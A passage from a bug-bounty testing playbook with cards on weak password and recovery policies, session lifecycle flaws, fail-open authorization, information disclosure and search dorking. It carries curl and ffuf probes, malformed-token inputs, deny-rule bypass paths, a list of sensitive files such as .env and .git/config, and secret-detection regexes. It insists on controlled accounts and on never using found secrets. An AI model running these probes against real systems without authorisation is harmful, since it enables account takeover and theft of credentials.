3. **Probe the server-side policy on signup, one candidate per fresh account:** `123456`, `password`, `aaaaaaaa`, the email local-part, `Password1`, a 1–3 character string. Send each raw (bypassing the JS meter): `curl -sk -H 'Content-Type: application/json' -d '{"email":"<fresh>@<mailtm>","password":"123456"}' https://<host>/api/register`. Expect: 2xx, then a login with that password succeeds, so the server accepts a top-breached password. → step 4.
4. **Parity across paths.** Repeat the weakest accepted candidate on change-password, reset-password, invite-accept, the mobile/API signup, and admin-created accounts (your own tenant). Expect: the policy is enforced on one path but not another. That inconsistency is the stronger report.
5. **Comparison semantics on your own account.** (a) Truncation: set an 80-character password, then log in with only its first 72 characters (bcrypt) or with the UI `maxlength` prefix. (b) Case folding: log in with the case swapped. (c) Trimming: append or prepend a space. Expect: a login that should fail succeeds, which means the effective keyspace is smaller than stated.
6. **Recovery guessability.** List the question set and estimate each answer space (colour ≈ 12; city ≈ a public `world-cities.csv` list). On **your own** account B, send at most 10 wrong answers then the right one, and record whether a lockout, CAPTCHA, or 429 ever appears (the rate-limit card covers the mechanics). Expect: no limit plus a small answer space, so the computed time-to-takeover is in minutes. Report the arithmetic and do not walk the list.
7. **Reset/OTP token structure.** Request 5–10 resets for B over a few minutes, all to your own mailbox. Record length, charset, and any decodable structure (`echo <tok> | base64 -d | xxd`; look for epoch seconds, the user ID, `md5(email+time)`), and check whether tokens increase monotonically. Also check expiry, single use, and whether older tokens die when a new one is issued. Expect: low entropy or a predictable structure. Ceiling: predict B's **next** token offline, then request it and show the prediction matches. Never use the prediction against anyone else.

**Oracle:** the validator registers a fresh controlled account with the weak candidate (for example `123456`) and logs in with it successfully. For recovery or token issues, the validator re-derives the structure from new tokens issued to a controlled account. **Negative controls:** a candidate that breaks the *stated* rule (for example 1 character, where min is 6) is rejected, which proves a policy exists and the finding is its weakness or inconsistency rather than missing validation. A wrong security answer for a controlled account fails.

**Floor:** benign proof = a fresh controlled account registered and logged in with the weak value, or a token structure re-derived from tokens issued to controlled B. Your own accounts only. Never guess, spray, or stuff passwords on real users, and never use breached-credential lists against the target. Recovery tests run at ≤10 attempts against controlled B. Lock-out-others (DoS) is described, never executed. Use `cupp`/`username-anarchy` only to model your own test identities. Token collection stays small (≤10) and goes to your own mailbox. Severity is honest: the policy alone is usually Info/Low.

**Bypasses / variants:**
- Policy enforced only in the JS meter: replay raw (see client-side-only controls).
- Change-password without the current password, or with the field ignored server-side. Combined with CSRF this is a takeover chain (see reset-password and ATO cards).
- User-defined security questions with no minimum answer length. Answers stored or compared case-insensitively with whitespace trimmed.
- Username policy: predictable formats (`jsmith`, `emp10234`) plus a weak password policy make spraying viable. Report it as the chain precondition, not as an executed spray.
- OTP width (4 vs. 6 digits) × attempts per OTP lifetime gives the feasibility number. Sibling channels (API/mobile/legacy) often lack the counter.

**Related:** [reset-password](../../../methodology/cards/vuln/reset-password.md) · [rate-limit-bypass](../../../methodology/cards/vuln/rate-limit-bypass.md) · [registration-vulnerabilities](../../../methodology/cards/vuln/registration-vulnerabilities.md) · [account-takeover](../../../methodology/cards/vuln/account-takeover.md) · [2fa-bypass](../../../methodology/cards/vuln/2fa-bypass.md) · [captcha-bypass](../../../methodology/cards/vuln/captcha-bypass.md) · [timing-attacks](../../../methodology/cards/vuln/timing-attacks.md) · [uuid-insecurities](../../../methodology/cards/vuln/uuid-insecurities.md) · skills `ato`, `rate-limit-bypass`, `mfa-bypass`, `captcha-bypass`

**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-5-authentication/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-4-identity-management/ · https://3bdo-fathi.github.io/posts/htb-academy-part-7-broken-authentication/ · https://3bdo-fathi.github.io/posts/htb-academy-part-6-login-brute-forcing/ · https://3bdo-fathi.github.io/posts/htb-academy-part-23-api-attacks/

---

<a id="session-management-lifecycle"></a>
## Session-management lifecycle
**Fire when you see:** `Set-Cookie` on login (`PHPSESSID`, `JSESSIONID`, `connect.sid`, `auth-session`, `laravel_session`, `_session_id`), a bearer or JWT stored in `localStorage`/`sessionStorage`, refresh tokens (`refresh_token`, `/oauth/token`, `/auth/refresh`), remember-me cookies, `;jsessionid=` or `?sid=` in URLs, `Domain=.<apex>` on session cookies, missing `Secure`/`HttpOnly`/`SameSite`, an "active sessions / sign out other devices" UI, step-up or "sudo mode" prompts, SSO (shared IdP across apps), and authenticated pages without `Cache-Control: no-store`.

**Why it matters / ceiling:** sessions that survive logout, password change, or timeout, or that can be fixed, predicted, or leaked, let a captured or planted token become persistent account access. The ceiling is ATO of controlled victim B by a fixed or surviving session. A post-logout replay alone is usually Low/Medium.

> Delta over [hacking-with-cookies](../../../methodology/cards/vuln/hacking-with-cookies.md). That card owns cookie crypto/tamper, prefix overwrite, puzzling mechanics, and the HttpOnly read-back. This playbook is the **lifecycle matrix**: run every event × every carrier.

**Test steps:**
1. **P0 precondition:** list every session carrier (cookie, bearer, refresh, remember-me) from the login HAR: `jq -r '.log.entries[] | .response.headers[] | select(.name|test("^set-cookie$";"i")) | .value' login.har | sort -u` and `jq -r '.log.entries[].request.headers[] | select(.name|test("^authorization$";"i")) | .value' *.har | cut -c1-30 | sort -u`. Set up controlled A on two separate Chrome profiles (A1, A2), plus B. Pick one authenticated **marker request** that returns A's email, for example `GET /api/me`. → If there's no authenticated state, stop.
2. **Attribute table** per carrier: `Secure`, `HttpOnly`, `SameSite`, `Domain`, `Path`, `Max-Age`/`Expires`, and the `__Host-`/`__Secure-` prefix. A `Domain=.<apex>` value → list the in-scope sibling subdomains that can read or set it (cookie-tossing card). A token in `localStorage` is readable by any same-origin XSS, so note it for XSS escalation. Expect: concrete gaps tied to an exposure path. Missing flags alone are often out of scope.
3. **Fixation, three shapes.** (a) Rotation: record the pre-login cookie, log in, compare. The same value means no rotation. (b) Permissive adoption: before login, set a well-formed value you chose (`PHPSESSID=bbfix00000000000000000000000001`) in A's profile, log in, and check whether the server kept it. Set it in DevTools → Application → Cookies, not with `document.cookie`, because browsers refuse to let script overwrite an existing `HttpOnly` cookie. (c) URL carrier: `GET /;jsessionid=<chosen>` or `?sid=<chosen>` is accepted and kept after login. Also re-check rotation after step-up, MFA completion, and role change. Expect: B logged in with an attacker-known ID. → Ceiling rung: plant on controlled B via the accepted vector and replay as A.
4. **Logout invalidation.** As A1, capture the marker request with its token, log out through the UI, and replay: `curl -sk -H 'Cookie: <A1_COOKIE>' https://<host>/api/me`. Do the same for the refresh token (`POST /auth/refresh`) and the remember-me cookie alone. Expect: 200 with A's email, meaning the session was not destroyed server-side.
5. **Credential-event invalidation.** With A1 and A2 both live, change A's password on A1, then replay A2's token. Repeat for email change, MFA enable/reset, completed password reset, and role downgrade by an admin (in your own tenant). Expect: A2 is still valid, so a stolen session survives the victim's remediation. This is the strongest lifecycle finding.
6. **Timeouts.** Idle: wait past the stated or expected idle limit plus a margin, then replay the marker once. Absolute: keep the session alive with one marker request every ~5 minutes past the stated maximum lifetime, then compare against the cookie's `Max-Age` and the server's behaviour. Expect: no server-side expiry.
7. **Concurrent sessions and remote revoke.** Log A in on A1 and A2, use "sign out other sessions" or remove the device in the session list from A1, then replay A2. Expect: A2 still works, so the revoke is cosmetic. Also note whether new logins are visible to the user at all.
8. **Token quality.** Collect 20–50 tokens from your own repeated logins, spaced out at low rate. Decode them and look for counters, timestamps, the user ID, or `md5(username)`. Analyse the saved list offline (Burp Sequencer's "Manual load" tab on a pasted list, with no live proxying). The source post recommends at least 128 bits of entropy; the OWASP Session Management Cheat Sheet's minimum is 64 bits, so treat an effective estimate below 64 bits as the finding threshold. Expect: a predictable structure. Ceiling: compute B's token from B's known attributes and send it **once**.
9. **Exposure paths** (each needs a concrete leak to count): a session ID in a URL leaking through `Referer` to a third-party asset (capture one from your own session); a session echoed in a response body or HTML comment; authenticated pages cacheable (`curl -sk -I -H 'Cookie: <A_COOKIE>' https://<host>/account | grep -iE 'cache-control|pragma'`) plus the Back button after logout still rendering; a token sent over `http://` (no `Secure` while the host answers on :80); SSO single-logout not propagated (log out of app X, replay app Y).

**Oracle:** the validator replays the captured controlled-A token **after** the lifecycle event (logout, password change, revoke, timeout) and observes 200 with A's identity marker. For fixation, the attacker-chosen ID is shown as authenticated as B after B's login. **Negative controls:** a request with no cookie returns 401 or a login redirect, and a token from a carrier that *is* properly invalidated (for example the main cookie when only the refresh token survives) returns 401. Together they show the replay harness is sound.

**Floor:** benign proof = one replay of controlled A's (or B's) token after the lifecycle event, showing only A's/B's identity marker. Controlled accounts and your own browsers only. No sniffing, no stealing other users' tokens, no XSS-based cookie exfiltration: the source labs' cookie grabbers and logger servers are reference-only. Keep-alive polling stays at ≤ 1 request per few minutes. Session tokens are redacted in every artefact. Predicting or fixing a session is demonstrated against B only, once.

**Bypasses / variants:**
- JWT/stateless sessions with no denylist stay valid until `exp` regardless of logout (see the JWT card for revocation and `jti`).
- Session puzzling: a recovery or registration step sets `session['user']`, and the authenticated pages trust it. Use B as the identity (see the cookie card).
- `Domain=.apex` plus any sibling takeover or XSS → cookie tossing or fixation from the sibling.
- Remember-me cookie that decodes to `user:password` or `base64(user:ts)` and survives a password change.
- Mobile refresh tokens with year-long lifetimes and no rotation. Replaying a refresh token that was already used still works, which means refresh tokens don't rotate.
- Coarse binding: the session is tied to IP or user agent only loosely. Replay from a second controlled client to measure it.

**Related:** [hacking-with-cookies](../../../methodology/cards/vuln/hacking-with-cookies.md) · [cookie-tossing](../../../methodology/cards/vuln/cookie-tossing.md) · [hacking-jwt-json-web-tokens](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md) · [csrf-cross-site-request-forgery](../../../methodology/cards/vuln/csrf-cross-site-request-forgery.md) · [account-takeover](../../../methodology/cards/vuln/account-takeover.md) · [referer-header-and-referrer-policy](../../../methodology/cards/vuln/referer-header-and-referrer-policy.md) · [saml-attacks](../../../methodology/cards/vuln/saml-attacks.md) · [oauth-to-account-takeover](../../../methodology/cards/vuln/oauth-to-account-takeover.md) · [cache-deception](../../../methodology/cards/vuln/cache-deception.md) · skills `cookie-security`, `jwt`, `ato`, `csrf`, `oauth`

**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-7-session-management/ · https://3bdo-fathi.github.io/posts/htb-academy-part-31-session-security/ · https://3bdo-fathi.github.io/posts/htb-academy-part-7-broken-authentication/ · https://3bdo-fathi.github.io/posts/htb-academy-part-14-using-web-proxies/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-5-authentication/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-12-client-side/

---

<a id="fail-open-error-handling"></a>
## Fail-open authorization & error-handling probing
**Fire when you see:** 500 pages carrying `Traceback (most recent call last)`, `at com.`/`at org.` frames, `System.NullReferenceException`, `SQLSTATE[`, `ORA-0`, `You have an error in your SQL syntax`, file paths (`/var/www/`, `C:\inetpub\`), a Werkzeug/Django yellow page, Laravel Ignition/Whoops, a Spring Whitelabel page with a `trace` field, `X-Debug-Token`, Symfony `/_profiler`, `display_errors`, a framework/version in `Server`/`X-Powered-By`, "Invalid parameter" on a bare page, inputs reflected inside error strings, authorization middleware fronting a separate auth or policy service (`/authz`, OPA, gateway JWT validation), and custom auth headers (`X-Tenant-ID`, `X-User-Role`).

**Why it matters / ceiling:** verbose errors give framework, version, paths, SQL, and internal hosts, which feed other cards (Info/Low alone). Fail-open (CWE-636) is the payable end: an error in the authorization path is caught as *allow*, so a malformed request receives protected data or runs a protected action. Ceiling = the protected function reached (auth bypass).

**Test steps:**
1. **P0 precondition:** an input map exists from the crawl, and a baseline exists for each response class: normal 200, 400, 401/403 (both logged-out and well-formed-but-invalid token), and 404. → If no baseline denies are recorded, collect them first.
2. **Server-layer provocation (one request each):** `curl -sk -i https://<host>/bb-nonexistent-12345` · `curl -sk -i 'https://<host>/%'` · `curl -sk -i 'https://<host>/%2e%2e/%2e%2e/'` · `curl -sk -i -X FOO https://<host>/` · `printf 'GET / HTTP/1.0\r\n\r\n' | openssl s_client -quiet -connect <host>:443 2>/dev/null | head -20`. Expect: server/proxy banners, versions, default error pages → route to the tech cards.
3. **Application error matrix, one variable per request, per mapped parameter:** wrong type (`id=abc`, `id[]=1`, `{"id":{"x":1}}`, `{"id":null}`, `{"id":true}`), boundary (`-1`, `0`, `99999999999999999999`, `1e309`), encoding (`%00`, `%ff`, `%c0%af`), a single 10,000-character value (`python3 -c 'print("A"*10000)'`), a missing required parameter, a duplicated parameter, malformed bodies (`{"a":`, `<x>`), and a wrong `Content-Type` (`text/plain` and `application/xml` on a JSON route). Stage these as an operator-fired batch at ≤ 1 request per second, read-only routes first; on write routes use only your own objects. Save every response and flag leaks: `grep -lE 'Traceback|at [a-z]+\.[A-Za-z.$]+\(|Exception|SQLSTATE|ORA-[0-9]{5}|SQL syntax|/var/www|inetpub|Whoops|Werkzeug|stack' resp/*`. Expect: a stack trace, SQL fragment, path, or internal host.
4. **Exploit what leaked.** SQL syntax error → SQLi card, starting from the same parameter. Werkzeug debugger or Django `DEBUG=True` settings dump → their tech cards, but never use the console (RCE is operator-gated and not fired). Input reflected in an error string → XSS card with a DOM marker. An "exists vs. not found" error delta → enumeration oracle (registration card). A partial write despite a 500 → re-read the object, because a 5xx that still writes is its own bug.
5. **Fail-open on authentication inputs (single requests, compared to the baseline deny):** `Authorization: Bearer ` (empty), `Bearer null`, `Bearer undefined`, `Bearer []`, a truncated JWT (drop the signature but keep the trailing dot), a JWT with invalid base64 in the payload, `Cookie: session=` (empty), `session[]=x`, a duplicate session cookie (valid + garbage, both orders), and a cookie with one byte flipped. Expect: 200 with protected data where a well-formed invalid token got 401. That is fail-open. → step 7.
6. **Fail-open on authorization inputs.** Send an unknown role, tenant, or state value the policy can't resolve (`X-Tenant-ID: bb-nonexistent`, `"role":"superuser2"`, `"status":"bb_unknown"`, an object ID of the wrong type so the ACL lookup throws while the data lookup succeeds, e.g. `"id":"7"` vs `7`), a missing optional header the middleware assumes is present, and an unexpected content-type on an authorization-checked write. Expect: allow where baseline denied, which means a `catch`/default branch returns allow. → step 7.
7. **Confirm and climb once.** Re-run the hit 3× for determinism, then try the single most benign protected *action* through the same malformed channel on your own object (controlled B for cross-user). Expect: the action is applied. → Stop and validate.

**Oracle:** for a leak, the validator re-sends the exact malformed request and sees the same trace markers (class/file/line, SQL text), while the well-formed request returns the normal body. For fail-open, the validator sends three requests: (1) no credentials → 401/403, (2) a well-formed invalid credential → 401/403, (3) the malformed variant → protected content or action. All three are deterministic over three replays.

**Floor:** benign proof = one redacted trace excerpt for a leak, or one protected read (or reversible action on your own object) via the malformed channel for fail-open. No availability impact. Oversized values are sent once at about 10 KB, never MB-scale. No fuzzing floods, no ReDoS patterns, no deep-nesting bombs, and no native-component overflow fuzzing (WSTG INPV-13 is reference-only). Never try to take the auth or policy service down to trigger fail-open: only single malformed requests. Secrets in error or debug pages (DB passwords, keys, env dumps) are reported and never used, and one redacted excerpt proves the leak. Stack traces alone are Info/Low, so don't inflate.

**Bypasses / variants:**
- Error shapes per framework: Spring Boot `?trace=true` (works only when `server.error.include-stacktrace=on_param`, named `on_trace_param` before Boot 2.3), ASP.NET `customErrors mode="Off"` (YSOD), Laravel `APP_DEBUG=true` (Ignition shows env), Rails dev mode routes list on a 404.
- GraphQL: malformed queries yield `extensions.exception.stacktrace`, and field suggestions leak schema.
- Code-review greps for fail-open in leaked or open source (desk only): Python `rg -nU 'except( Exception)?( as \w+)?:\s*\n\s*(return True|pass)'`; Node `rg -nU 'catch\s*\(\w*\)\s*\{\s*(return\s+)?next\(\)'`; Java `rg -nU 'catch \(\w+ \w+\) \{\s*return true;'` (`-U` lets `\s`/`\n` span lines); `switch` defaults on role that return allow; timeout handlers that skip the check.
- Gateway vs. app: the gateway validates JWT format only and the app trusts `X-User-*` headers the gateway would set, so send those headers directly when the gateway is bypassable (origin IP in scope). Set any identity header only to controlled B's ID or role, never a real user's, and fire one read.
- Error-message oracle: "Invalid parameter" on a bare endpoint means a parameter is expected, so fuzz names and then values.

**Related:** [login-bypass](../../../methodology/cards/vuln/login-bypass.md) · [pentesting-web](../../../methodology/cards/tech/pentesting-web.md) · [debug-and-admin-endpoints](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [werkzeug](../../../methodology/cards/tech/werkzeug.md) · [django](../../../methodology/cards/tech/django.md) · [laravel](../../../methodology/cards/tech/laravel.md) · [spring-actuators](../../../methodology/cards/tech/spring-actuators.md) · [sql-injection](../../../methodology/cards/vuln/sql-injection.md) · [sensitive-information-exfiltration](../../../methodology/cards/vuln/sensitive-information-exfiltration.md) · [hacking-jwt-json-web-tokens](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md) · [json-xml-yaml-hacking](../../../methodology/cards/vuln/json-xml-yaml-hacking.md) · [graphql](../../../methodology/cards/vuln/graphql.md) · skills `info-and-document-disclosure`, `auth-bypass`, `jwt`, `tech-python-web`, `security-review`

**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-9-error-handling/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-11-secure-design-principles/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-21-information-disclosure/ · https://3bdo-fathi.github.io/posts/htb-academy-part-28-cross-site-scripting-xss/ · https://3bdo-fathi.github.io/posts/htb-academy-part-38-web-fuzzing/

---

# Information disclosure & recon (no-card topics)

> Supplementary playbooks for topics with no dedicated technique card. They hold only the **delta**: anything a card already covers is linked, not repeated. Leads for hypotheses, never evidence. Floor overrides the sources everywhere: secrets are proven present and reported, never used. One record proves access. Controlled accounts only (attacker A and victim B, both yours). The operator fires every request.

---

<a id="generic-information-disclosure"></a>
## Generic information disclosure
**Fire when you see:** `Server:`/`X-Powered-By:`/`X-AspNet-Version:`/`X-Generator:`/`X-Runtime:`/`X-Debug*` headers, stack-trace strings (`Traceback (most recent call last)`, `at com.`, `.java:NN`, `on line NN`, `ORA-NNNNN`, `SQLSTATE`, `Whitelabel Error Page`, `Werkzeug Debugger`, Laravel Ignition, Django yellow page, ASP.NET YSOD), `Index of /`, `<!-- TODO`/`<!-- password`, `//# sourceMappingURL=` or `SourceMap:`/`X-SourceMap:` header, 200s on `.git/HEAD`/`.env`/`.DS_Store`/`*.bak`/`*.swp`/`server-status`, `robots.txt` Disallow of `/backup`/`/old`, internal IPs (`10.`, `172.16-31.`, `192.168.`) or paths (`/var/www`, `C:\inetpub`) in a body.
**Why it matters / ceiling:** what a leak is worth depends on what it lets you do next. At the top of the ladder: a live credential or key (report it, never use it), the full source or VCS history (offline audit leads to real bugs), or cross-user PII. Banners, versions and bare traces with no secret in them are Informational, and most programs exclude them. Never inflate them.
**Test steps:**
1. **P0 precondition.** Host is in scope. Record two baselines: `curl -sk -D base.hdr -o base.body https://$H/` and a soft-404 `curl -sk -D 404.hdr -o 404.body "https://$H/$(openssl rand -hex 6)"`. Expect a stable 404 size/hash. Next: use it as the `-fs`/`-fw` filter in every sweep below.
2. **Banner sweep.** `curl -skI https://$H/ | grep -iE '^(server|x-powered-by|x-aspnet(mvc)?-version|x-generator|x-runtime|x-debug|x-backend|x-served-by|via|x-envoy|x-amz-|x-ms-)'`. Expect product/version. Next: route to the matching tech card. A version match alone is disposition `unreached`, not a finding.
3. **Sensitive-file catalogue** (rate-capped, operator-launched): `ffuf -u https://$H/FUZZ -mc all -fs <404size> -rate 5 -w - <<'EOF'` with the following entries **one per line** in the heredoc (ffuf reads `-w -` from stdin line by line; a single space-separated line is one entry): `.git/HEAD .git/config .svn/entries .svn/wc.db .hg/requires .bzr/branch-format .DS_Store .env .env.bak .env.local .env.production .env.example .htpasswd .npmrc .docker/config.json docker-compose.yml Dockerfile web.config web.config.bak appsettings.json appsettings.Development.json application.yml application.properties settings.py local_settings.py config.php.bak wp-config.php.bak wp-config.php~ database.sql dump.sql backup.zip backup.tar.gz site.zip www.zip server-status server-info phpinfo.php info.php test.php debug.log error.log storage/logs/laravel.log _profiler/ elmah.axd trace.axd .vscode/sftp.json .idea/workspace.xml composer.lock package.json`, terminated by `EOF`. A template-driven second pass: `nuclei -l live.txt -t http/exposures/ -rl 5 -silent` (exposure templates are GET-only detections). Expect a non-baseline 200. Next: confirm with `curl -sk -r 0-2047 URL | head -c 400` and `curl -skI URL` (Content-Type/Length). Prove that archives and dumps exist from their headers and size; do not pull the whole file.
4. **Name inference from every real file X** found by crawl: `X.bak X.old X.orig X.save X~ .X.swp .X.swo X_old X.1 X.txt Copy%20of%20X #X#`. Expect source served as `text/plain`/`application/octet-stream`. Next: `strings` a `.swp` (or `vim -r` inside a sandbox) to recover the edited file.
5. **VCS / metadata-file recovery.** These are the delta beyond [git.md](../../../methodology/cards/tech/git.md).
   - `.DS_Store`: `python3 -I -c 'import sys;from ds_store import DSStore;d=DSStore.open(sys.argv[1],"r");print("\n".join(sorted({e.filename for e in d})))' ds.bin` (pip package `ds_store`; open read-only, since the library's default mode is read-write) lists filenames in that directory. Feed them back to step 3, one directory at a time.
   - `.svn/wc.db`: `sqlite3 wc.db "select local_relpath,checksum from NODES where kind='file'"`. The checksum column reads `$sha1$<40hex>`; strip the `$sha1$` prefix. Then fetch `/.svn/pristine/<first2hex>/<40hex>.svn-base` for ONE file to prove source recovery. Legacy SVN (< 1.7) uses `.svn/entries` and `.svn/text-base/<file>.svn-base` instead.
   - `.hg/`: `rip-hg.pl -v -u https://$H/.hg/` (dvcs-ripper).
   - Expect source or history. Next: offline audit (`wide-source-code-search.md`), then a secrets scan (step 8).
6. **Error provocation.** The input matrix lives in [pentesting-web.md](../../../methodology/cards/tech/pentesting-web.md). The delta is reading the responses with `grep -nEi 'Traceback|at [a-z]+\.[A-Za-z0-9_.$]+\(|\.java:[0-9]+|on line [0-9]+|ORA-[0-9]{5}|SQLSTATE|error in your SQL syntax|OLE DB|/var/www|/home/[a-z]|C:\\\\?inetpub|(10|192\.168|172\.(1[6-9]|2[0-9]|3[01]))\.[0-9]+\.[0-9]+|Whitelabel|DEBUG *= *True|APP_KEY|Werkzeug|Ignition' resp.*`. Also re-send each error request with `Accept: application/json` and with `?debug=1` / `X-Debug: 1`, because JSON error handlers are often more verbose. Expect a trace, path, SQL fragment or internal host. Next: framework debug page → [werkzeug.md](../../../methodology/cards/tech/werkzeug.md) / [django.md](../../../methodology/cards/tech/django.md) / [laravel.md](../../../methodology/cards/tech/laravel.md) / [spring-actuators.md](../../../methodology/cards/tech/spring-actuators.md). SQL fragment → sqli. Internal host → SSRF target list.
7. **Comments, bundles, source maps.**
   - Comments: `perl -0ne 'print "$1\n---\n" while /<!--(.*?)-->/gs' page.html | grep -iE 'todo|fixme|pass|key|token|internal|staging|admin|api'`. Run it over every crawled page, including paths taken from `robots.txt` Disallow lines and fetched directly (dev pages reached that way often carry keys or staff emails in comments).
   - Source maps: for each bundle B, `tail -c 300 B | grep -o 'sourceMappingURL=[^ *]*'`. Also probe `B.map` blind, since the map can exist even when the bundle doesn't reference it, and check the `SourceMap` header.
   - Recover sources with `sourcemapper -url B.map -output recovered/` or `shuji`. The `.map` track is in [other-js-tricks.md](../../../methodology/cards/vuln/other-js-tricks.md).
   - Expect hidden routes, feature flags, keys. Next: step 8, and send routes to BFLA/IDOR testing.
8. **Secret-regex sweep over everything on disk** (recon dir, recovered sources, dumped VCS). Run `rg -n --pcre2 -o` with:
   - AWS `(A3T[A-Z0-9]|AKIA|ASIA|AGPA|AIDA|AROA)[A-Z0-9]{16}`, plus AWS secret near a key `(?i)aws.{0,20}secret.{0,20}['"][A-Za-z0-9/+=]{40}['"]`
   - Google `AIza[0-9A-Za-z_\-]{35}`, `GOCSPX-[A-Za-z0-9_\-]{28}`
   - Slack `xox[baprs]-[0-9A-Za-z-]{10,}`, `hooks\.slack\.com/services/T[0-9A-Z]+/B[0-9A-Z]+/[0-9A-Za-z]+`
   - GitHub `gh[pousr]_[A-Za-z0-9]{36}`, `github_pat_[A-Za-z0-9_]{82}`; GitLab `glpat-[A-Za-z0-9_\-]{20}`
   - Stripe `(sk|rk)_live_[0-9A-Za-z]{24,}`; Twilio `SK[0-9a-fA-F]{32}`; SendGrid `SG\.[\w-]{22}\.[\w-]{43}`; Mailgun `key-[0-9a-f]{32}`; npm `npm_[A-Za-z0-9]{36}`; Anthropic `sk-ant-[A-Za-z0-9_\-]{20,}`
   - JWT `eyJ[\w-]+\.eyJ[\w-]+\.[\w-]+`; private key `-----BEGIN [A-Z ]*PRIVATE KEY-----`; GCP service account `"type": *"service_account"`
   - Azure storage `DefaultEndpointsProtocol=https?;AccountName=[^;]+;AccountKey=`; DB URI `(postgres(ql)?|mysql|mongodb(\+srv)?|redis|amqp)://[^:\s/]+:[^@\s]+@`
   - Generic `(?i)(api[_-]?key|secret|passw(or)?d|client_secret|token)["'\s:=]{1,4}[A-Za-z0-9/+_\-]{12,}`
   
   Follow with `gitleaks detect -s ./loot --no-banner` (scans git history, so use it on a git-dumper output), `gitleaks dir ./loot --no-banner` for plain directories (gitleaks ≥ 8.19; older builds: `gitleaks detect --no-git -s ./loot`), and `trufflehog filesystem ./loot --no-verification`. Run trufflehog with **`--no-verification`**: its verify mode logs in to the provider with the secret it found, which counts as using it.
9. **Impact decision tree (floor-adjusted).**
   - **Secret:** prove it is real and reachable without using it. It is served by a live in-scope URL on replay. It passes format/checksum (for example the GitHub token CRC tail). It is not a placeholder (`EXAMPLE`, `xxxx`, `changeme`). It is a secret class, not a publishable one (`sk_live_` is a secret; `pk_live_` and a Firebase web config are publishable). For an AWS key ID, the owning account can be found with `aws sts get-access-key-info --access-key-id AKIA…` run under **your own** credentials, which does not use the leaked secret, and only if the program allows it. Then report. A liveness call with the secret itself happens only if the program explicitly authorizes it, and the operator fires it.
   - **Source:** offline audit.
   - **Version:** CVE lead, disposition `unreached` until shown working.
   - **Hosts/IPs:** SSRF and Host-header targets.
   - **IDs/emails:** IDOR seeds.
   - **PII:** one redacted record, stop.
   - **Nothing actionable:** coverage row, do not submit.
**Oracle:** a clean-context (cookie-less) replay of the single GET returns 200 with the same sensitive bytes (sha256 matches the captured body, or the secret string is present). Negative control: a random sibling path on the same host returns the step-1 baseline 404 shape. For errors, the exact malformed input reproduces the same trace twice, and the well-formed input does not.
**Floor:** the source's "validate the key" steps (`aws sts get-caller-identity` with the leaked key, `enumerate-iam`, trufflehog `--only-verified`) authenticate with the secret, so they are reference-only. Never download a full DB dump or backup; headers, size and the first bytes are enough. Never open an interactive debugger console (Werkzeug/Ignition) to run code. Keep the error matrix bounded (10k-char values, not MB). If a listing or dump shows real-user data, capture one redacted record and stop.
**Bypasses / variants:**
- Dotfile deny rules matched literally: `/.git//HEAD`, `/%2egit/HEAD`, `/.git;/HEAD` (Tomcat/Spring path params), `/static/..%2f.git/HEAD`, `/.GIT/HEAD` (IIS, case-insensitive).
- Rules enforced only at the CDN: same path on the origin IP or on another vhost ([uncovering-cloudflare.md](../../../methodology/cards/tech/uncovering-cloudflare.md)).
- Suffix blocks on `.map`/`.bak`: try upper-case extensions and encoded dots.
- IIS 8.3 short names reveal backup names ([iis-internet-information-services.md](../../../methodology/cards/tech/iis-internet-information-services.md)). Apache `server-status`/`server-info` handlers ([apache.md](../../../methodology/cards/tech/apache.md)).
- Retired files that are still served: Wayback list → live re-check (next playbook).
- Name-based vhosts with no DNS record: the same file sweep under a different `Host:` (found with `gobuster vhost -u https://$H -w <list> --append-domain`, rate-capped) often reaches a dev site with no deny rules. Re-run the vhost search on each vhost found, because nested dev levels are hardened least.
**Related:** [git.md](../../../methodology/cards/tech/git.md) · [github-leaked-secrets.md](../../../methodology/cards/recon/github-leaked-secrets.md) · [wide-source-code-search.md](../../../methodology/cards/recon/wide-source-code-search.md) · [debug-and-admin-endpoints.md](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [spring-actuators.md](../../../methodology/cards/tech/spring-actuators.md) · [pentesting-web.md](../../../methodology/cards/tech/pentesting-web.md) · [fuzzing.md](../../../methodology/cards/recon/fuzzing.md) · [other-js-tricks.md](../../../methodology/cards/vuln/other-js-tricks.md) · [web-vulnerabilities-methodology.md](../../../methodology/cards/vuln/web-vulnerabilities-methodology.md) · [nginx.md](../../../methodology/cards/tech/nginx.md) · skills `info-and-document-disclosure`, `token-scan`, `web-fuzzing`, `bb-doctrine-recon`, `evidence-hygiene`
**Sources:** https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-21-information-disclosure/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-2-information-gathering/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-9-error-handling/ · https://3bdo-fathi.github.io/posts/htb-academy-part-3-information-gathering-web-edition/

---

<a id="search-engine-dorking-web-archives"></a>
## Search-engine dorking & web archives
**Fire when you see:** a new apex or subsidiary in scope, a CDN/WAF-fronted apex (forgotten hosts are the soft spot), a 404 on a path that JS or robots still references, `robots.txt` Disallow entries, a bundle hash that changed (old versions may hold removed routes or keys), or an origin IP found (Bing `ip:`).
**Why it matters / ceiling:** search indexes and archives keep files the target has since deleted or never linked. Ceiling: a config, backup or log that is still live on an in-scope host, a secret still valid in the current deploy, or retired endpoints that are still routed. A dork or archive hit is only a lead. The finding is the live fetch.
**Test steps:**
1. **P0 precondition.** List the scoped apexes and wildcard rules. Note which third-party hosts the program counts (most do not count `trello.com`, `postman.com`, etc., even when the leaked data belongs to the target). Dorking and archive queries never touch the target. Re-checks on the live host do, so keep them rate-capped.
2. **Engine operators** (same dork on each engine, because their indexes differ):
   - Google: `site: -site: inurl: intitle: intext: filetype:/ext: "…" OR AROUND(n) before:YYYY-MM-DD after:`. `cache:` is retired, so use archives instead.
